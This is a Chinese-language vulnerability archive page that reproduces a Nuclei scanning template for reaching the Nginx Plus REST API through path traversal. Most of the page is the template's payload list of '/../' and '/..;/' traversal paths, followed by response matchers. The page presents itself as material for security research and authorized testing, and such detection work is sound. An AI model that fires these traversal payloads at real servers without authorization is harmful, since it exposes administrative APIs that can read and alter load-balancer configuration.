---
title: 'nginx-api-traversal: Nginx Plus Rest API - Traversal'
cve: ''
severity: 高危
type: ''
vendor: nginx
product: nginx-api-traversal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nginx/nginx-api-traversal.yaml
biupoc_url: https://poc.biu.life/ti/U-OIm3S3PMh2apzfU_-7llsAvFZQUwQRKt3PSAyuawY_2SEFYJYHU0Em1yPaJJQeRM9zaWGz9swlYJQtbi18vB6nwSo
references:
- https://zoidsec.medium.com/breaking-parse-logic-gain-access-to-nginx-api-read-write-upstreams-1cb062aa44ca
- https://nginx.org/en/docs/http/ngx_http_api_module.html
- https://docs.nginx.com/nginx/admin-guide/load-balancer/dynamic-configuration-api/
- https://www.secjuice.com/breaking-parser-logic-gain-access-to-nginx-plus-api-read-write-upstreams/
- https://portswigger.net/bappstore/a5fdd2cdffa6410eb530de5a4c294d3a
- https://hakaisecurity.io/nginx-alias-traversal/insights-blog/
- https://xvnpw.github.io/posts/path_traversal_in_authorization_context_in_kong_and_f5_nginx/
- https://www.invicti.com/web-application-vulnerabilities/path-traversal-via-misconfigured-nginx-alias
---

# nginx-api-traversal: Nginx Plus Rest API - Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U-OIm3S3PMh2apzfU_-7llsAvFZQUwQRKt3PSAyuawY_2SEFYJYHU0Em1yPaJJQeRM9zaWGz9swlYJQtbi18vB6nwSo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nginx-api-traversal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Access to Nginx Plus Rest API was discovered.

## PoC

```yaml
id: nginx-api-traversal

info:
  name: Nginx Plus Rest API - Traversal
  author: encodedguy
  severity: high
  description: |
    Access to Nginx Plus Rest API was discovered.
  reference:
    - https://nginx.org/en/docs/http/ngx_http_api_module.html
    - https://x.com/akshaysharma71/status/1825815869953552844
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
  tags: nginx,fuzz,misconfig,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"

    payloads:
      paths:
        - "/api/1/nginx"
        - "/api/2/nginx"
        - "/api/3/nginx"
        - "/api/5/nginx"
        - "/api/9/nginx"
        - "/../../../../../../api/1/nginx"
        - "/../../../../../../api/2/nginx"
        - "/../../../../../../api/3/nginx"
        - "/../../../../../../api/5/nginx"
        - "/../../../../../../api/9/nginx"
        - "/../../../../../api/1/nginx"
        - "/../../../../../api/2/nginx"
        - "/../../../../../api/3/nginx"
        - "/../../../../../api/5/nginx"
        - "/../../../../../api/9/nginx"
        - "/../../../../api/1/nginx"
        - "/../../../../api/2/nginx"
        - "/../../../../api/3/nginx"
        - "/../../../../api/5/nginx"
        - "/../../../../api/9/nginx"
        - "/../../../api/1/nginx"
        - "/../../../api/2/nginx"
        - "/../../../api/3/nginx"
        - "/../../../api/5/nginx"
        - "/../../../api/9/nginx"
        - "/../../api/1/nginx"
        - "/../../api/2/nginx"
        - "/../../api/3/nginx"
        - "/../../api/5/nginx"
        - "/../../api/9/nginx"
        - "/../api/1/nginx"
        - "/../api/2/nginx"
        - "/../api/3/nginx"
        - "/../api/5/nginx"
        - "/../api/9/nginx"
        - "/..;/..;/..;/..;/..;/..;/api/1/nginx"
        - "/..;/..;/..;/..;/..;/..;/api/2/nginx"
        - "/..;/..;/..;/..;/..;/..;/api/3/nginx"
        - "/..;/..;/..;/..;/..;/..;/api/5/nginx"
        - "/..;/..;/..;/..;/..;/..;/api/9/nginx"
        - "/..;/..;/..;/..;/..;/api/1/nginx"
        - "/..;/..;/..;/..;/..;/api/2/nginx"
        - "/..;/..;/..;/..;/..;/api/3/nginx"
        - "/..;/..;/..;/..;/..;/api/5/nginx"
        - "/..;/..;/..;/..;/..;/api/9/nginx"
        - "/..;/..;/..;/..;/api/1/nginx"
        - "/..;/..;/..;/..;/api/2/nginx"
        - "/..;/..;/..;/..;/api/3/nginx"
        - "/..;/..;/..;/..;/api/5/nginx"
        - "/..;/..;/..;/..;/api/9/nginx"
        - "/..;/..;/..;/api/1/nginx"
        - "/..;/..;/..;/api/2/nginx"
        - "/..;/..;/..;/api/3/nginx"
        - "/..;/..;/..;/api/5/nginx"
        - "/..;/..;/..;/api/9/nginx"
        - "/..;/..;/api/1/nginx"
        - "/..;/..;/api/2/nginx"
        - "/..;/..;/api/3/nginx"
        - "/..;/..;/api/5/nginx"
        - "/..;/..;/api/9/nginx"
        - "/..;/api/1/nginx"
        - "/..;/api/2/nginx"
        - "/..;/api/3/nginx"
        - "/..;/api/5/nginx"
        - "/..;/api/9/nginx"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "version"
          - "build"
          - "address"
          - "load_timestamp"
        condition: and

      - type: word
        part: content_type
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205defdb29ac69f680b1acf26f02d7463b6c80de13653a48274a5b23a50c750e710221009a0dba7c96fd9a0e533c7497f4c0034bd751761c6132c7f3236ec0ff74553ba6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginx-api-traversal-nginx-plus-rest-api-traversal.yaml`](../../pocs/2025/2025_nginx-api-traversal-nginx-plus-rest-api-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nginx/nginx-api-traversal.yaml
- https://zoidsec.medium.com/breaking-parse-logic-gain-access-to-nginx-api-read-write-upstreams-1cb062aa44ca
- https://nginx.org/en/docs/http/ngx_http_api_module.html
- https://docs.nginx.com/nginx/admin-guide/load-balancer/dynamic-configuration-api/
- https://www.secjuice.com/breaking-parser-logic-gain-access-to-nginx-plus-api-read-write-upstreams/
- https://portswigger.net/bappstore/a5fdd2cdffa6410eb530de5a4c294d3a
- https://hakaisecurity.io/nginx-alias-traversal/insights-blog/
- https://xvnpw.github.io/posts/path_traversal_in_authorization_context_in_kong_and_f5_nginx/
- https://www.invicti.com/web-application-vulnerabilities/path-traversal-via-misconfigured-nginx-alias
